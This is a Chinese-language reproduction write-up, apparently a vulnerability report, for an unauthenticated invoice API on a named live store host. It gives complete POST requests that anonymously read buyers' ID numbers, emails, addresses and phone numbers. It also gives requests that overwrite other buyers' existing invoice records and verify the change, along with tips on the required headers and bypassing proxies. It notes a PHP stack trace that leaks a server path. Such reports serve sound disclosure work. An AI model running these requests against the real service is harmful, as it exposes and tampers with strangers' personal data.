# MonPay 店铺 API 发票端点无鉴权（复现文档）

## 前置
- 站点为 MonPay 店铺前台（PHP，`app/controller/StoreController.php`）。
- 零账号、零 Token、零 Cookie。必需的只有三个请求头：
  ```
  Content-Type: application/json
  Origin: https://mini.seagm.com
  M-Store: monpay
  ```

## 1) 匿名读取发票 PII
```
POST /api/store/get-invoice-info HTTP/1.1
Host: mini.seagm.com
Content-Type: application/json
Origin: https://mini.seagm.com
M-Store: monpay

{}
```
```
HTTP 200, 3468 bytes
{"errcode":200,"data":[
  {"id":286,"merchant_id":10002,"buyer_id":10000,
   "buyer_identity":"<ID>","buyer_email":"<EMAIL>","buyer_address":"<ADDR>",
   "buyer_contact_number":"<PHONE>","buyer_name":"..."},
  ... 共 6 条 ...
],"message":"success"}
```
判据：`errcode=200` 且 `data` 非空；记录都属于同一共享 Guest `buyer_id=10000`。

## 2) 匿名写入 / 覆盖
```
POST /api/store/save-invoice-info HTTP/1.1
Host: mini.seagm.com
Content-Type: application/json
Origin: https://mini.seagm.com
M-Store: monpay

{"invoice_type":"personal","buyer_country_code":"MYS","buyer_state_code":"01",
 "buyer_city_name":"<MARKER_CITY>","buyer_name":"<MARKER_NAME>",
 "buyer_identity":"<MARKER_ID>","buyer_email":"<MARKER>@x.invalid",
 "buyer_address":"<MARKER_ADDR>","buyer_contact_number":"<MARKER_PHONE>",
 "invoice_remark":"<MARKER>"}
```
```
HTTP 200
{"errcode":200,"data":[],"message":"success"}
```

## 3) 回读验证篡改
再次执行第 1 步：原 `id=298` 的 `buyer_name`、`buyer_identity`、`invoice_remark`
已从原值变为本次提交的 marker 值 → 确认匿名请求可覆盖既有他人记录。

## 附加信息泄漏
`/api/store/get-invoice-download` 缺参时抛 PHP 堆栈，泄漏绝对路径：
```
/var/www/seagm-mini-store-api/app/controller/StoreController.php:286
```

## 判据汇总
- 成功读：200 + `errcode:200` + `data` 数组含 buyer_identity/buyer_email/buyer_address 等字段。
- 成功写：200 + `errcode:200` + `message:"success"`，且回读同 id 内容变为我方 marker。
- 阴性对照：不存在的路径应 404；缺 `M-Store` 头应回空/报错（用于区分「接口本身就通」与「路由兜底」）。

## 失败常见原因
- 漏 `M-Store: monpay`：请求进默认店铺分支，拿不到 Guest 记录。
- 漏 `Origin`：前置校验或 CORS 层直接拒。
- GET 方式请求：该 API 仅接受 POST JSON。
- 经代理发起：响应被代理改写，判据失真；用 `--noproxy '*'` 直连。

## 边界
- 写入影响的是共享 Guest 账号（`buyer_id=10000`）名下的发票记录，不是任意用户；但记录本身属于其他匿名买家，仍构成数据篡改。
- 评估时先记录原始值，写入最小 marker，结束后回滚。